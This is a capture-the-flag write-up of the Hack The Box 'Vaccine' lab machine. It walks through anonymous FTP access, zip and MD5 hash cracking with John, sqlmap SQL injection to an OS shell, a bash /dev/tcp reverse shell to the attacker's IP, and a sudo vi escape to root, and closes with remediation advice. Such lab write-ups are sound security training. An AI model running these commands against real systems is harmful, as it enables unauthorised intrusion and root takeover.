-------------------------
Prerequisites & Lab Setup
-------------------------

- Attacker OS: Kali Linux
- Target Machine: Hack The Box – Vaccine
- Target IP Address: 10.129.17.120
- Kali Tunnel IP: 10.10.15.73 (tun0)
- Connection Profile: OpenVPN (tun0)

-------------------------
Executive Summary
-------------------------

Vaccine is an entry-level Linux machine demonstrating risks associated with weak password policies, unauthenticated anonymous FTP file exposures, legacy MD5 credential hashes, SQL injection vulnerabilities, and misconfigured sudo privileges. The path is: anonymous FTP exposes a protected backup archive → crack it for web source → crack an MD5 in that source for admin login → SQL injection on the dashboard → postgres shell → sudo abuse on vi for root. Note: the box was restarted during the engagement, so live callback and SSH addresses differed from the initial scan target (see per-step notes).

-------------------------
Methodology Note
-------------------------

Each step below lists the command, the key result observed, and why that result drives the next action. Secret material (session cookies, recovered passwords, flag contents) is intentionally omitted — the goal is the decision chain, not the answers. Hashes shown are observable proof from tool or source output, not credentials.

-------------------------
Task 1: Initial Network Infrastructure Assessment
-------------------------

**Command**
```
nmap -sC -sV -p- --open 10.129.17.120
```

**Result**  
Three open TCP ports surfaced:

- 21/tcp — vsftpd 3.0.3, anonymous login allowed (`ftp-anon` reported "Anonymous FTP login allowed"); a `backup.zip` file (2533 bytes) was listed.
- 22/tcp — OpenSSH 8.0p1 Ubuntu
- 80/tcp — Apache 2.4.41, page title "MegaCorp Login"; the `PHPSESSID` cookie was observed with `httponly` not set.

**Why it matters**  
Anonymous FTP is an immediate exposure worth pulling, and it already hints at a backup archive to crack.
Port 80 is a custom PHP login app, which implies a DB-backed auth query, and a likely injection target once valid credentials are held.

-------------------------
Task 2 – 3: FTP Service & Backup Download
-------------------------

**Command**
```
ftp 10.129.17.120
# login: anonymous / (blank password)
# get backup.zip
```

**Result**  
Anonymous authentication succeeded and `backup.zip` (2533 bytes) was retrieved. It is password-protected at the archive level.

**Why it matters**  
A protected archive with no obvious source of the password means the archive is cracked offline — no network interaction needed.

-------------------------
Task 4 – 5: John the Ripper & Web Credentials
-------------------------

1\. **Step A — extract the archive hash**
```
zip2john backup.zip > backup.txt
```

**Result**  
`backup.txt` contains a `PKZIP` hash line for the archived files. (No plain text recovered yet.)

**Why it matters**  
John cannot read the zip directly; the hash is the crackable artefact.

2\. **Step B — crack the archive password**
```
john backup.txt
```

**Result**  
John recovers the archive password (redacted). `unzip backup.zip` then succeeds and reveals `index.php` and `style.css`.

**Why it matters**  
`index.php` is the application source — and source leaks credentials.

3\. **Step C — extract and crack the application hash**
The `index.php` source hard-codes an admin check comparing `md5($_POST['password'])` to a fixed 32-char hex string:

```
<HASH>
```

**Commands**
```
echo '<HASH>' > hash.txt
john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

**Result**  
John cracks the Raw-MD5 hash to the admin password (redacted). Valid web login credentials are thereby obtained.

**Why it matters**  
A working admin session is the prerequisite for the dashboard's `search` parameter to be reachable as an authenticated user.

-------------------------
Task 6: Sqlmap & Remote Code Execution
-------------------------

1\. **Step A — establish a session**
Log in to the web interface with the recovered admin credentials; the server issues a `PHPSESSID` cookie (`PHPSESSID=<REDACTED>`).

2\. **Step B — confirm injection**
```
sqlmap -u "http://10.129.17.120/dashboard.php?search=*" --cookie="PHPSESSID=<REDACTED>" --batch --banner --dbs
```

**Result**  
sqlmap confirms PostgreSQL as the backend and reports four viable techniques (boolean-based blind, error-based, stacked queries, time-based blind). `--dbs` returns the `public` schema as the only application-bearing namespace (alongside system schemas `pg_catalog` and `information_schema`).

**Why it matters**  
Stacked queries being available means out-of-band command execution is possible — `--os-shell` is viable, not just data theft.

3\. **Step C — obtain a shell**
```
sqlmap -u "http://10.129.17.120/dashboard.php?search=*" --cookie="PHPSESSID=<REDACTED>" --os-shell --batch
```

**Result**  
sqlmap's os-shell is limited, so a Netcat reverse-shell payload was triggered to call back to the Netcat listener on the Kali host.

**Listener (Kali host)**
```
nc -lvnp 4545
```

**Result**  
The listener caught a connection from the target. A shell as the `postgres` OS user was obtained, but it was non-interactive; the following errors confirmed the lack of a PTY:

```
bash: cannot set terminal process group (2203): Inappropriate ioctl for device
bash: no job control in this shell
```

**Payload run inside os-shell (target side)**
```
bash -c 'bash -i &>/dev/tcp/10.10.15.73/4545 <&1' &
```

**Why it matters**  
An initial foothold as `postgres` is established, but the Netcat channel is non-interactive (no full PTY), so `sudo -l` and other prompt-driven actions must run from a proper login shell, not this channel. (Kali tunnel IP `10.10.15.73`, listener port `4545`)

-------------------------
Task 7: Privilege Escalation
-------------------------

1\. **Step A — recover the DB role credential**
```
sqlmap -u "http://10.129.17.120/dashboard.php?search=*" --cookie="PHPSESSID=<REDACTED>" --batch --passwords
```

**Result**   
sqlmap reported "no clear password(s) found" and enumerated the role hash:

```
postgres [1]:
password hash: <HASH>
```

**Why it matters**  
PostgreSQL stores `md5(password || username)`. If the hash can be reversed, the recovered password may serve as the OS `postgres` account password for a stable SSH login.

2\. **Step B — reverse the hash**
PostgreSQL MD5 = `md5(password || username)`. A web search was used to corroborate the candidate input string; a local reverse check confirmed it by reproducing the extracted hash:

```
echo -n '<PASSWORD>postgres' | md5sum
```

(Password redacted; only the verification method is shown.)

**Result**  
The candidate password's MD5 matches the extracted `<HASH>`, validating it.

3\. **Step C — pivot to SSH**
```
ssh postgres@<CURRENT-IP>
```

**Result**  
An interactive SSH session as `postgres` is established. (The IP differs here because the box was restarted after the earlier steps; the live address was `10.129.18.210`. The current target address must be substituted.)

**Why it matters**  
A real PTY is now available, so `sudo -l` will execute properly — the blocker encountered in the Netcat shell is bypassed.

4\. **Step D — enumerate sudo rights**
```
sudo -l
```

**Result**  
`sudo -l` returned (verbatim):

```
Matching Defaults entries for postgres on vaccine:
    env_keep+="LANG LANGUAGE LINGUAS LC_* _XKB_CHARSET",
    env_keep+="XAPPLRESDIR XFILESEARCHPATH XUSERFILESEARCHPATH",
    secure_path="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin",
    mail_badpass

User postgres may run the following commands on vaccine:
    (ALL) /bin/vi /etc/postgresql/11/main/pg_hba.conf
```

**Why it matters**  
`vi` launched via `sudo` can spawn a shell escape; A classic privesc vector because the editor runs with root privileges.

5\. **Step E — root via vi escape**
```
sudo /bin/vi /etc/postgresql/11/main/pg_hba.conf
```
Then, from inside vi:
```
:!/bin/bash
```

**Result**  
The shell escape drops the session into a root shell (prompt becomes `root@vaccine`). Root access is attained.

-------------------------
Flags
-------------------------

- **User Flag (`user.txt`)**: Located within the postgres user home directory (`/var/lib/postgresql/user.txt`), a 33-byte file owned by `postgres`.
- **Root Flag (`root.txt`)**: Located within the root user home directory (`/root/root.txt`), a 33-byte file.

-------------------------
Tools Used
-------------------------

| Tool | Purpose |
|------|---------|
| Nmap | Network mapping engine used for target service detection and validation of open TCP listening ports. |
| John the Ripper | Password cracking suite used to recover archive keys and application MD5 password hashes. |
| Sqlmap | Automated SQL injection and database takeover tool used to enumerate schemas and spawn an OS shell. |
| Netcat | Core network piping utility configured as an active socket handler to capture inbound reverse connection shells. |

-------------------------
Remediation Recommendations
-------------------------

1. **Implement Strong Password Policies and Hashing**: Ensure web applications utilise modern, computationally expensive password hashing algorithms (`uch as bcrypt or Argon2`) instead of legacy MD5 hashes, and maintain complex credentials for archive backups.
2. **Sanitise and Validate Input Parameters**: Fix database injection vulnerabilities across all dynamic web components (`dashboard.php`) by using parameterised queries and prepared statements to neutralise SQL injection vectors.
3. **Audit Sudo Configurations**: Restrict user privilege rules (`sudo -l`) meticulously. Eliminate unsafe sudo permissions on text editors like vi or vim that allow native command execution escapes into root environments.

---
> ← [Back to Home](Home) | [Next → Personal Projects: Supply Chain Attack Lab](https://github.com/StealthBitOps/supply-chain-attack-lab.git)
